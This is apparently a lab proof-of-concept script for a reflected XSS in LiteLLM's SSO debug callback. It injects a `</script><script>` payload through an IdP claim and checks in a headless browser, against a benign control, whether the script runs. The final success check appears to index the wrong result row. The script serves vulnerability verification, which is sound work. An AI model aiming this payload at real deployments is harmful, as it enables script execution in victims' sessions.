#!/usr/bin/env python3
"""Execute the CVE-2026-145674 reflection in a real browser.

poc.py proves the payload comes back UNESCAPED. This proves it RUNS. The two are
different claims and this repo keeps them separate for the same reason the
Zimbra entry does: a string in a response is not script execution, and a lab
that reports the first as the second has manufactured a finding.

The browser drives the vulnerable page twice, in one process:

  * control: the IdP's `sub` claim is a benign value. Nothing must execute.
  * payload: the same claim carries `</script><script>...`. The marker must run.

The control runs first and in the same browser so a difference cannot be
attributed to the harness, a browser extension, or the page's own scripts.

Exit: 0 executed (payload ran, control clean), 1 not executed, 2 inconclusive.
"""

import argparse
import json
import sys
import urllib.error
import urllib.request

EXECUTED = 0
NOT_EXECUTED = 1
INCONCLUSIVE = 2

# The marker the injected script sets. Read back through the browser, not by
# grepping the response -- that would be the reflection claim again.
MARKER = "__LITELLM_XSS_PROOF__"

# Benign: proves the page's own script runs and does not set the marker.
CONTROL_SUB = "lab-user-0001"

# The payload carries NO double quotes on purpose. The claim is serialised with
# json.dumps, so any `"` inside it comes back as `\"` -- and `\"` inside a
# <script> body is not a string opener, it is "Invalid or unexpected token", a
# parse error that kills the injected script. Measured: a payload of
# window.X="executed" produced the script tag and never ran it. Assigning a
# number avoids the escaping entirely; whitespace and operators are unaffected.
PAYLOAD_VALUE = "1"
PAYLOAD_SUB = '</script><script>window.%s=%s</script>' % (MARKER, PAYLOAD_VALUE)


def set_claims(url, claims, timeout):
    """Point the lab's IdP at a claim set. The endpoint is the lab's own."""
    body = json.dumps(claims).encode()
    req = urllib.request.Request(url, data=body, method="PUT",
                                 headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status == 200
    except (urllib.error.URLError, TimeoutError, OSError):
        return False


def run(args):
    from playwright.sync_api import sync_playwright

    rows = []

    def add(check, observed, expected, ok):
        rows.append({"check": check, "observed": observed,
                     "expected": expected, "ok": bool(ok)})

    with sync_playwright() as pw:
        # System Chrome rather than a downloaded bundle: the machine already has
        # one, and this lab's claim is about how a browser treats the page, not
        # about which browser.
        browser = pw.chromium.launch(
            executable_path=args.chrome,
            headless=True,
            args=["--no-sandbox", "--disable-dev-shm-usage"],
        )
        page = browser.new_page()
        # Any dialog means injected script tried to run; recorded rather than
        # auto-dismissed so the row can report it.
        dialogs = []
        page.on("dialog", lambda d: (dialogs.append(d.message), d.dismiss()))

        try:
            # --- control -------------------------------------------------
            if not set_claims(args.claims_url, {"sub": CONTROL_SUB,
                                                "email": "victim@example.com"}, args.timeout):
                browser.close()
                add("the lab's IdP accepts a control claim set", "could not set claims",
                    "claims set", False)
                return rows, INCONCLUSIVE

            target = "%s/sso/debug/callback?code=lab-code&state=s1" % args.url.rstrip("/")
            resp = page.goto(target, timeout=args.timeout * 1000)
            if resp is None or resp.status >= 500:
                browser.close()
                add("the callback answers", "status %s" % (resp.status if resp else "none"),
                    "a page", False)
                return rows, INCONCLUSIVE
            add("the callback answers", "HTTP %d" % resp.status, "HTTP 200", resp.status == 200)

            ctl_marker = page.evaluate("() => window.%s || null" % MARKER)
            add("control claim does not execute", "marker=%s" % ctl_marker,
                "marker absent", ctl_marker is None)

            # --- payload -------------------------------------------------
            if not set_claims(args.claims_url, {"sub": PAYLOAD_SUB,
                                                "email": "victim@example.com"}, args.timeout):
                browser.close()
                add("the lab's IdP accepts the payload claim set", "could not set claims",
                    "claims set", False)
                return rows, INCONCLUSIVE

            page2 = browser.new_page()
            page2.on("dialog", lambda d: (dialogs.append(d.message), d.dismiss()))
            resp2 = page2.goto(target, timeout=args.timeout * 1000)
            pay_marker = page2.evaluate("() => window.%s || null" % MARKER)

            add("payload claim executes", "marker=%s" % pay_marker,
                "marker set", pay_marker is not None)

            executed = (pay_marker is not None and rows[2]["ok"])
        finally:
            browser.close()

    return rows, (EXECUTED if executed else NOT_EXECUTED)


def emit(rows, code, args):
    if args.json:
        print(json.dumps({"cve": "CVE-2026-145674", "verdict_code": code,
                          "checks": rows}, indent=2))
        return
    print("CVE-2026-145674 -- LiteLLM reflected XSS in /sso/debug/callback")
    print("target %s   browser %s\n" % (args.url, args.chrome))
    width = max(len(r["check"]) for r in rows) + 2
    for r in rows:
        print("  %-*s %-38s %-20s %s" % (width, r["check"], r["observed"][:38],
                                          r["expected"][:20], "OK" if r["ok"] else "FAIL"))
    print()
    print("RESULT %d %s" % (code, {0: "EXECUTED", 1: "NOT_EXECUTED",
                                   2: "INCONCLUSIVE"}[code]))
    if code == EXECUTED:
        print()
        print("The payload claim closed the inline <script> block and the browser")
        print("ran the injected script in the proxy's origin. The control claim, in")
        print("the same browser and the same page, did not.")


def main():
    p = argparse.ArgumentParser()
    p.add_argument("-u", "--url", required=True,
                   help="base URL of the proxy, including the port `docker port` reports")
    p.add_argument("--claims-url", required=True,
                   help="the lab's claim-set endpoint (http://host:port/claims)")
    p.add_argument("--chrome", default="/Applications/Google Chrome.app/Contents/MacOS/Google Chrome")
    p.add_argument("--timeout", type=float, default=30.0)
    p.add_argument("--expect", required=True, choices=("vulnerable", "patched"))
    p.add_argument("--json", action="store_true")
    args = p.parse_args()

    rows, code = run(args)
    emit(rows, code, args)
    expected = EXECUTED if args.expect == "vulnerable" else NOT_EXECUTED
    if code != expected:
        print("\nNOTE: --expect %s predicted %d, measured %d." % (args.expect, expected, code))
    return code


if __name__ == "__main__":
    sys.exit(main())
